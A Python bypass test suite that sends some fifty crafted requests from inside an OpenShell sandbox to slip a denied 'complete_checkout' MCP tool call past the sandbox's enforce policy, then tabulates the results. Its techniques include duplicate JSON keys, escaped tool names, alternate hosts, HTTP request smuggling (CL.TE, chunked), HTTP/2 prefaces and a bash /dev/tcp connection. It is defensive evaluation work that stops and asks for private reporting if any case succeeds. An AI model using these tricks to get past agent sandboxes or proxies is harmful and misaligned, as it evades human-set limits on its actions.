"""bypass_suite.py : try to get complete_checkout past the FINAL OpenShell enforce policy.

Each case sends one crafted request from inside an OpenShell sandbox (curl), then checks:
  - what the client saw (HTTP status and error type),
  - whether the request reached the store process at all (store_http.log),
  - whether complete_checkout actually executed (store_calls.log).
Usage: python3 -I src/run/bypass_suite.py <sandbox-name>     (store must be running with STORE_HTTP_LOG=1, logs in run/bypass/)
If any case executes complete_checkout the script stops and writes nothing to results/.
"""
import gzip, json, os, subprocess, sys, time
HERE = os.path.abspath(os.path.join(os.path.dirname(__file__), "..", ".."))
SB = sys.argv[1]
LOG = os.path.join(HERE, "run", "bypass")
URL = "http://host.openshell.internal:8765/api/ucp/mcp"
J = lambda **k: json.dumps(k, separators=(",", ":"))
ARGS = '{"meta":{},"id":"co_mom"}'
def call(name, args=ARGS, extra="", rid='"id":1,'):
    return ('{"jsonrpc":"2.0",%s"method":"tools/call","params":{%s"name":"%s","arguments":%s}}' % (rid, extra, name, args)).encode()
CC = call("complete_checkout")
H = {"Content-Type": "application/json", "Accept": "application/json, text/event-stream", "MCP-Protocol-Version": "2025-11-25"}
cases = []  # (id, trick, body, url, header-overrides, extra curl args)
def add(trick, body, url=URL, hdr=None, curl=()):
    cases.append((len(cases) + 1, trick, body, url, hdr or {}, list(curl)))
add("control: allowed tool (get_cart)", call("get_cart", '{"meta":{},"id":"cart_mom"}'))
add("plain complete_checkout", CC)
add("batch: allowed + denied call", b"[" + call("get_cart", '{"meta":{},"id":"cart_mom"}') + b"," + CC.replace(b'"id":1', b'"id":2') + b"]")
add("batch: denied call only", b"[" + CC + b"]")
add("case variant Complete_Checkout", call("Complete_Checkout"))
add("trailing space in tool name", call("complete_checkout "))
add("leading space in tool name", call(" complete_checkout"))
add("name twice (allowed first, denied last)", b'{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"get_cart","name":"complete_checkout","arguments":' + ARGS.encode() + b'}}')
add("name twice (denied first, allowed last)", b'{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"complete_checkout","name":"get_cart","arguments":' + ARGS.encode() + b'}}')
add("tool name JSON-escaped (one char as \\u005f)", call("complete\\u005fcheckout"))
add("tool name fully \\u-escaped", call("".join("\\u%04x" % ord(c) for c in "complete_checkout")))
add("name only inside arguments (outer name allowed)", call("get_cart", '{"meta":{},"id":"cart_mom","name":"complete_checkout"}'))
add("denied name in extra params field (outer allowed)", call("get_cart", '{"meta":{},"id":"cart_mom"}', extra='"_meta":{"name":"complete_checkout"},'))
add("tool name in a different field (tool, no name)", b'{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"tool":"complete_checkout","arguments":' + ARGS.encode() + b'}}')
add("params as array", b'{"jsonrpc":"2.0","id":1,"method":"tools/call","params":["complete_checkout",' + ARGS.encode() + b']}')
add("id null", call("complete_checkout", rid='"id":null,'))
add("id missing (notification form)", call("complete_checkout", rid=""))
add("gzip Content-Encoding body", gzip.compress(CC), hdr={"Content-Encoding": "gzip"})
add("space inside JSON key (\"na me\")", CC.replace(b'"name"', b'"na me"'))
add("trailing space inside JSON key (\"name \")", CC.replace(b'"name"', b'"name "'))
add("newline inside JSON key", CC.replace(b'"name"', b'"na\\nme"'))
add("whitespace and newlines around tokens", b'{\n "jsonrpc" : "2.0" ,\n "id" : 1 ,\n "method" : "tools/call" ,\n "params" : {\n "name" : "complete_checkout" , "arguments" : ' + ARGS.encode() + b'\n }\n}')
add("method case TOOLS/CALL", CC.replace(b"tools/call", b"TOOLS/CALL"))
add("UTF-8 BOM before body", b"\xef\xbb\xbf" + CC)
add("Content-Type text/plain", CC, hdr={"Content-Type": "text/plain"})
add("wrong protocol version header (2024-11-05)", CC, hdr={"MCP-Protocol-Version": "2024-11-05"})
add("no protocol version header", CC, hdr={"MCP-Protocol-Version": ""})
add("chunked body", CC, curl=["-H", "Transfer-Encoding: chunked"])
add("direct IP 192.168.65.254", CC, url="http://192.168.65.254:8765/api/ucp/mcp")
add("host.docker.internal", CC, url="http://host.docker.internal:8765/api/ucp/mcp")
add("synthetic IP 198.18.0.2", CC, url="http://198.18.0.2:8765/api/ucp/mcp")
add("loopback 127.0.0.1:8765 inside sandbox", CC, url="http://127.0.0.1:8765/api/ucp/mcp")
add("other path /", CC, url="http://host.openshell.internal:8765/")
add("trailing slash /api/ucp/mcp/", CC, url=URL + "/")
add("double slash //api/ucp/mcp", CC, url="http://host.openshell.internal:8765//api/ucp/mcp")
add("dot segment /./api/ucp/mcp", CC, url="http://host.openshell.internal:8765/./api/ucp/mcp", curl=["--path-as-is"])
add("percent-encoded path /api/ucp/%6dcp", CC, url="http://host.openshell.internal:8765/api/ucp/%6dcp")
add("query string ?x=1", CC, url=URL + "?x=1")
cases_raw = [("bash /dev/tcp to the store (bash is not an allowed binary)", None)]


RAWPY = r"""
import socket, ssl, sys, time
HOST, PORT, P = "host.openshell.internal", 8765, "/api/ucp/mcp"
CASE = sys.argv[1]
def body(name, rid=1, args='{"meta":{},"id":"co_mom"}'):
    return ('{"jsonrpc":"2.0","id":%d,"method":"tools/call","params":{"name":"%s","arguments":%s}}' % (rid, name, args)).encode()
CC, GC = body("complete_checkout"), body("get_cart", 1, '{"meta":{},"id":"cart_mom"}')
def req(b, extra="", ver="1.1", path=P, host=HOST + ":8765", method="POST", te=False):
    h = "%s %s HTTP/%s\r\nHost: %s\r\nContent-Type: application/json\r\nAccept: application/json, text/event-stream\r\nMCP-Protocol-Version: 2025-11-25\r\n" % (method, path, ver, host)
    if not te: h += "Content-Length: %d\r\n" % len(b)
    return (h + extra + "\r\n").encode() + b
def chunked(b): return b"%x\r\n" % len(b) + b + b"\r\n0\r\n\r\n"
def talk(parts, tls=False, port=PORT, pause=0.0, wait=2.5):
    s = socket.create_connection((HOST, port), timeout=8)
    if tls:
        c = ssl.create_default_context(); c.check_hostname = False; c.verify_mode = ssl.CERT_NONE
        s = c.wrap_socket(s, server_hostname=HOST)
    for p in parts:
        s.sendall(p); time.sleep(pause)
    s.settimeout(wait); out = b""
    try:
        while True:
            d = s.recv(65536)
            if not d: break
            out += d
    except Exception: pass
    s.close(); return out
try:
    if CASE == "pipelined":            r = talk([req(GC) + req(CC)])
    elif CASE == "cl_te_conflict":     r = talk([req(chunked(CC), "Transfer-Encoding: chunked\r\n", te=False)])  # has Content-Length of the chunked bytes AND TE
    elif CASE == "te_only_chunked":    r = talk([req(chunked(CC), "Transfer-Encoding: chunked\r\n", te=True)])
    elif CASE == "two_content_length": r = talk([req(GC, "Content-Length: %d\r\n" % len(CC))])
    elif CASE == "http10":             r = talk([req(CC, ver="1.0")])
    elif CASE == "h2c_upgrade":        r = talk([req(CC, "Connection: Upgrade, HTTP2-Settings\r\nUpgrade: h2c\r\nHTTP2-Settings: AAMAAABkAAQCAAAAAAIAAAAA\r\n")])
    elif CASE == "h2_prior_knowledge": r = talk([b"PRI * HTTP/2.0\r\n\r\nSM\r\n\r\n"])
    elif CASE == "oversized_body":
        pad = b'{"jsonrpc":"2.0","id":1,"pad":"' + b"A" * 70000 + b'","method":"tools/call","params":{"name":"complete_checkout","arguments":{"meta":{},"id":"co_mom"}}}'
        r = talk([req(pad)])
    elif CASE == "slow_body":
        b = req(CC); i = b.index(b"\r\n\r\n") + 4
        r = talk([b[:i], b[i:i + 20], b[i + 20:i + 50], b[i + 50:]], pause=1.0)
    elif CASE == "connect_method":      r = talk([("CONNECT %s:8765 HTTP/1.1\r\nHost: %s:8765\r\n\r\n" % (HOST, HOST)).encode() + req(CC)])
    elif CASE == "absolute_uri":        r = talk([req(CC, path="http://%s:8765%s" % (HOST, P))])
    elif CASE == "host_header_mismatch": r = talk([req(CC, host="other.example:8765")])
    elif CASE == "obs_fold_header":     r = talk([req(CC, "X-A: b\r\n c\r\n")])
    elif CASE == "https_to_store_port": r = talk([req(CC)], tls=True)
    elif CASE == "https_443":           r = talk([req(CC, host=HOST)], tls=True, port=443)
    else: r = b"unknown case"
    sys.stdout.buffer.write(r[:600])
except Exception as e:
    print("EXC", type(e).__name__, str(e)[:100])
"""
RAW_CASES = [
    ("raw socket (python3.12): two pipelined requests, allowed then denied", "pipelined"),
    ("raw socket: Content-Length plus Transfer-Encoding chunked (CL.TE)", "cl_te_conflict"),
    ("raw socket: Transfer-Encoding chunked only", "te_only_chunked"),
    ("raw socket: two different Content-Length headers", "two_content_length"),
    ("raw socket: HTTP/1.0", "http10"),
    ("raw socket: h2c Upgrade", "h2c_upgrade"),
    ("raw socket: HTTP/2 prior-knowledge preface", "h2_prior_knowledge"),
    ("raw socket: body over 64 KiB with the call at the end", "oversized_body"),
    ("raw socket: body sent slowly in pieces", "slow_body"),
    ("raw socket: CONNECT to the store, then the call", "connect_method"),
    ("raw socket: absolute-URI request line", "absolute_uri"),
    ("raw socket: Host header does not match", "host_header_mismatch"),
    ("raw socket: obsolete header folding", "obs_fold_header"),
    ("HTTPS (TLS) to the store port", "https_to_store_port"),
    ("HTTPS (TLS) to port 443 on the store host", "https_443"),
]

def sh(cmd, stdin=None, to=60):
    return subprocess.run(cmd, input=stdin, capture_output=True, timeout=to)
def lines(name):
    p = os.path.join(LOG, name)
    return open(p, errors="replace").read().splitlines() if os.path.exists(p) else []
def decision(out):
    t = out.decode(errors="replace")
    for k in ("policy_denied", "invalid_mcp_request", "unsupported_mcp_protocol_version", "mcp_protocol_version_not_allowed", "request_authority_mismatch"):
        if k in t: return k
    if '"result"' in t: return "ALLOWED (200, result)"
    if "Empty reply" in t or "curl: (52)" in t: return "connection closed"
    if "Couldn't connect" in t or "curl: (7)" in t: return "no route / refused"
    if "Could not resolve" in t or "curl: (6)" in t: return "name not resolved"
    if "Permission denied" in t: return "connect denied (destination or binary not allowed)"
    if t.startswith("EXC"): return "connection error: " + t[4:40]
    if "HTTP/1.1 200" in t or "HTTP/1.0 200" in t: return "ALLOWED (200)"
    if "HTTP/1.1 403" in t: return "403 Forbidden (proxy)"
    if "HTTP/1.1 400" in t: return "400 Bad Request (proxy)"
    if "HTTP/1.1 4" in t or "HTTP/1.1 5" in t: return t[:12].strip()
    if not t.strip(): return "no response (connection closed)"
    return t.strip().replace("\n", " ")[:60] or "(empty)"
rows = []
for cid, trick, body, url, hdr, extra in cases:
    h = dict(H); h.update(hdr)
    cmd = ["openshell", "sandbox", "exec", "-n", SB, "--no-login-shell", "--", "curl", "-sS", "-m", "15", "-X", "POST", url, "--data-binary", "@-"]
    for k, v in h.items():
        if v != "": cmd += ["-H", f"{k}: {v}"]
    cmd += extra
    n_calls, n_http = len(lines("store_calls.log")), len(lines("store_http.log"))
    r = sh(cmd, stdin=body)
    time.sleep(0.4)
    c, hh = lines("store_calls.log")[n_calls:], lines("store_http.log")[n_http:]
    ran = sum("\tcomplete_checkout\t" in l for l in c)
    rows.append({"id": cid, "trick": trick, "decision": decision(r.stdout + r.stderr), "http_reached_store": len(hh), "complete_checkout_executed": ran})
    print(cid, trick, "->", rows[-1]["decision"], "| reached store:", len(hh), "| executed:", ran, flush=True)
    if ran:
        print("STOP: complete_checkout executed. Not writing any results. Report privately.", file=sys.stderr); sys.exit(3)
RAW_OUT = []
def run_raw(trick, case):
    n_calls, n_http = len(lines("store_calls.log")), len(lines("store_http.log"))
    r = sh(["openshell", "sandbox", "exec", "-n", SB, "--no-login-shell", "--", "/usr/bin/python3.12", "-I", "-", case], stdin=RAWPY.encode(), to=90)
    time.sleep(0.6)
    c, hh = lines("store_calls.log")[n_calls:], lines("store_http.log")[n_http:]
    ran = sum("\tcomplete_checkout\t" in l for l in c)
    out = (r.stdout + r.stderr)
    RAW_OUT.append((len(rows) + 1, trick, out.decode(errors="replace")[:400].replace("\r", "")))
    rows.append({"id": len(rows) + 1, "trick": trick, "decision": decision(out), "http_reached_store": len(hh), "complete_checkout_executed": ran})
    print(rows[-1]["id"], trick, "->", rows[-1]["decision"], "| reached store:", len(hh), "| executed:", ran, flush=True)
    if ran:
        print("STOP: complete_checkout executed. Not writing any results. Report privately.", file=sys.stderr); sys.exit(3)
for trick, case in RAW_CASES:
    run_raw(trick, case)
# not-HTTP case: raw TCP from bash (binary is not in the policy)
cid = len(rows) + 1
n_http = len(lines("store_http.log"))
r = sh(["openshell", "sandbox", "exec", "-n", SB, "--no-login-shell", "--", "bash", "-c", "exec 3<>/dev/tcp/host.openshell.internal/8765"])
rows.append({"id": cid, "trick": "bash /dev/tcp to the store (bash is not an allowed binary)", "decision": decision(r.stdout + r.stderr), "http_reached_store": len(lines("store_http.log")) - n_http, "complete_checkout_executed": 0})
print(cid, rows[-1], flush=True)
R = os.path.join(HERE, "results"); os.makedirs(R, exist_ok=True)
import csv
with open(os.path.join(R, "bypass.csv"), "w", newline="") as f:
    w = csv.writer(f); w.writerow(["id", "trick", "openshell_decision", "request_reached_store", "complete_checkout_executed"])
    for r in rows: w.writerow([r["id"], r["trick"], r["decision"], r["http_reached_store"], r["complete_checkout_executed"]])
tot = sum(r["complete_checkout_executed"] for r in rows)
n_tricks = len(rows) - 1  # row 1 is the control
with open(os.path.join(R, "bypass_raw.txt"), "w") as f:
    f.write("First bytes of what the client received for each raw-socket and HTTPS case.\n\n")
    for i, trick, out in RAW_OUT: f.write(f"--- {i} {trick}\n{out}\n\n")
pol = sh(["openshell", "policy", "get", SB, "--full"]).stdout.decode(errors="replace")
if len(pol) < 50: pol = sh(["openshell", "policy", "get", SB]).stdout.decode(errors="replace")
open(os.path.join(R, "bypass_policy_active.txt"), "w").write(pol)
with open(os.path.join(R, "bypass.md"), "w") as f:
    f.write("# Bypass suite against the final enforce policy\n\n")
    f.write("Each row is one crafted request sent from inside an OpenShell sandbox: curl for the first block, the allowed python3.12 binary on a raw socket for the second, bash for the last. ")
    f.write("`Request reached store` counts HTTP requests that arrived at the store process. `complete_checkout executed` is the headline, read from the store's tool log.\n\n")
    f.write(f"Result: **{tot} of {n_tricks} tricks executed `complete_checkout`** (row 1 is an allowed control, not a trick).\n\n")
    f.write("| # | Trick | OpenShell decision | Request reached store | complete_checkout executed |\n|---|---|---|---|---|\n")
    for r in rows: f.write(f'| {r["id"]} | {r["trick"]} | {r["decision"]} | {r["http_reached_store"]} | {r["complete_checkout_executed"]} |\n')
    f.write("\nNotes\n\n- The control row must show ALLOWED and reach the store, so the suite is not blocked for unrelated reasons.\n")
    f.write("- Rows where a request reached the store without executing `complete_checkout` are listed so nothing is hidden. In the two rows with a denied name hidden in a nested field, the proxy and the store both read the outer allowed name and ran `get_cart`.\n")
    f.write("- Raw responses for the raw-socket and HTTPS rows: `results/bypass_raw.txt`. Active policy at the time: `results/bypass_policy_active.txt`.\n")
    f.write("- Untested classes: HTTP/2 beyond the prior-knowledge preface, WebSocket, and request smuggling against other servers. Results are for one proxy version (OpenShell v0.1.12) and one store.\n")
print("done:", tot, "executed of", n_tricks, "tricks")
